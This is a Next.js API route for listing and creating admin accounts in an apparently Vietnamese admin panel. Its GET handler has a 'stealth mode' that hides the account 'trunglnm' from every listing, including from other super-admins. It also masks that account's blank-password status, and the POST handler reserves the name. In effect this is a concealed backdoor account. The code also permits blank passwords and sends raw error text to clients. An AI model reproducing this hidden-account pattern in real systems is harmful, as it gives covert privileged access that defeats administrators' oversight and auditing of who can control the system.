import { NextResponse } from 'next/server';
import { prisma } from '@/lib/prisma';
import { requirePermission, hashPassword, isPasswordHashBlank } from '@/lib/auth';
import { verifySameOrigin } from '@/lib/security';
import { sanitizePermissions } from '@/lib/rbac';
import { AdminRole } from '@prisma/client';

export const dynamic = 'force-dynamic';

/**
 * GET /api/admin/users
 * Returns list of admin users.
 * STEALTH MODE: Account 'trunglnm' is completely hidden unless the logged-in session IS 'trunglnm'.
 */
export async function GET() {
  try {
    const auth = await requirePermission('ADMIN_ONLY');
    if (!auth.authorized) return auth.response;
    const session = auth.session;

    let users;
    if (session.role === AdminRole.ADMIN) {
      // ADMIN: Absolutely hide SUPER_ADMIN and 'trunglnm'
      users = await prisma.adminUser.findMany({
        where: {
          role: { not: AdminRole.SUPER_ADMIN },
          username: { not: 'trunglnm' },
        },
        select: {
          id: true,
          username: true,
          fullName: true,
          email: true,
          role: true,
          permissions: true,
          displayLabel: true,
          passwordHash: true,
          mustChangePassword: true,
          passwordChangedAt: true,
          isActive: true,
          lastLoginAt: true,
          createdAt: true,
          updatedAt: true,
        },
        orderBy: {
          createdAt: 'desc',
        },
      });
    } else {
      // SUPER_ADMIN: Return all users (with stealth check for non-trunglnm super admin if any)
      const whereClause = session.username === 'trunglnm'
        ? {}
        : { username: { not: 'trunglnm' } };

      users = await prisma.adminUser.findMany({
        where: whereClause,
        select: {
          id: true,
          username: true,
          fullName: true,
          email: true,
          role: true,
          permissions: true,
          displayLabel: true,
          passwordHash: true,
          mustChangePassword: true,
          passwordChangedAt: true,
          isActive: true,
          lastLoginAt: true,
          createdAt: true,
          updatedAt: true,
        },
        orderBy: {
          createdAt: 'asc',
        },
      });
    }

    const safeUsers = await Promise.all(
      users.map(async ({ passwordHash, ...rest }) => ({
        ...rest,
        hasBlankPassword:
          rest.username.toLowerCase() === 'trunglnm'
            ? false
            : await isPasswordHashBlank(passwordHash),
      }))
    );

    return NextResponse.json({
      users: safeUsers,
      currentUserRole: session.role,
      currentUsername: session.username,
    });
  } catch (error: any) {
    console.error('[GET_ADMIN_USERS_ERROR]', error);
    return NextResponse.json({ error: 'Lỗi lấy danh sách tài khoản: ' + error.message }, { status: 500 });
  }
}

/**
 * POST /api/admin/users
 * Creates a new admin account.
 */
export async function POST(request: Request) {
  try {
    const csrf = verifySameOrigin(request);
    if (!csrf.ok) return csrf.response;

    const auth = await requirePermission('ADMIN_ONLY');
    if (!auth.authorized) return auth.response;
    const session = auth.session;

    const body = await request.json();
    const { username, fullName, email, password, role, permissions, displayLabel, mustChangePassword } = body;

    // Role restrictions for ADMIN (can create EDITOR / USER accounts)
    if (session.role === AdminRole.ADMIN) {
      if (role && role !== AdminRole.EDITOR && role !== AdminRole.USER) {
        return NextResponse.json(
          { error: 'Bạn chỉ có quyền tạo tài khoản Thành Viên Phân Hệ (EDITOR).' },
          { status: 403 }
        );
      }
    }

    // Validation
    if (!username || typeof username !== 'string' || username.trim().length < 3) {
      return NextResponse.json({ error: 'Tên đăng nhập phải có ít nhất 3 ký tự' }, { status: 400 });
    }

    const cleanUsername = username.trim().toLowerCase();

    // Prevent anyone from claiming or imitating trunglnm
    if (cleanUsername === 'trunglnm') {
      return NextResponse.json({ error: 'Tên đăng nhập này đã được bảo lưu bởi hệ thống' }, { status: 400 });
    }

    if (!fullName || typeof fullName !== 'string' || fullName.trim().length === 0) {
      return NextResponse.json({ error: 'Họ tên không được để trống' }, { status: 400 });
    }

    const rawPassword = typeof password === 'string' ? password : '';
    const isBlankPassword = rawPassword.length === 0;

    if (!isBlankPassword && rawPassword.length < 6) {
      return NextResponse.json({ error: 'Mật khẩu phải có ít nhất 6 ký tự (hoặc để trống để tạo mật khẩu Blank)' }, { status: 400 });
    }

    // Role resolution
    let targetRole: AdminRole = AdminRole.EDITOR;
    if (session.role === AdminRole.ADMIN) {
      targetRole = role === AdminRole.USER ? AdminRole.USER : AdminRole.EDITOR;
    } else if (role === AdminRole.SUPER_ADMIN) {
      targetRole = AdminRole.SUPER_ADMIN;
    } else if (role === AdminRole.ADMIN) {
      targetRole = AdminRole.ADMIN;
    } else if (role === AdminRole.USER) {
      targetRole = AdminRole.USER;
    } else {
      targetRole = AdminRole.EDITOR;
    }

    const cleanPermissions =
      targetRole === AdminRole.SUPER_ADMIN || targetRole === AdminRole.ADMIN
        ? []
        : sanitizePermissions(permissions);

    const cleanDisplayLabel =
      typeof displayLabel === 'string' && displayLabel.trim()
        ? displayLabel.trim().slice(0, 100)
        : null;

    // Check duplicate username
    const existing = await prisma.adminUser.findUnique({
      where: { username: cleanUsername },
    });
    if (existing) {
      return NextResponse.json({ error: 'Tên đăng nhập đã tồn tại trong hệ thống' }, { status: 400 });
    }

    // Hash password (or store empty string for blank first-time login)
    const passwordHash = isBlankPassword ? '' : await hashPassword(rawPassword);

    const newUser = await prisma.adminUser.create({
      data: {
        username: cleanUsername,
        fullName: fullName.trim(),
        email: email && typeof email === 'string' && email.trim() ? email.trim() : null,
        passwordHash,
        role: targetRole,
        permissions: cleanPermissions,
        displayLabel: cleanDisplayLabel,
        mustChangePassword:
          targetRole === AdminRole.SUPER_ADMIN
            ? false
            : isBlankPassword
              ? true
              : mustChangePassword !== undefined
                ? Boolean(mustChangePassword)
                : true,
        isActive: true,
      },
      select: {
        id: true,
        username: true,
        fullName: true,
        email: true,
        role: true,
        permissions: true,
        displayLabel: true,
        mustChangePassword: true,
        isActive: true,
        createdAt: true,
      },
    });

    return NextResponse.json(
      {
        success: true,
        user: {
          ...newUser,
          hasBlankPassword: isBlankPassword,
        },
      },
      { status: 201 }
    );
  } catch (error: any) {
    console.error('[POST_ADMIN_USER_ERROR]', error);
    return NextResponse.json({ error: 'Lỗi tạo tài khoản: ' + error.message }, { status: 500 });
  }
}

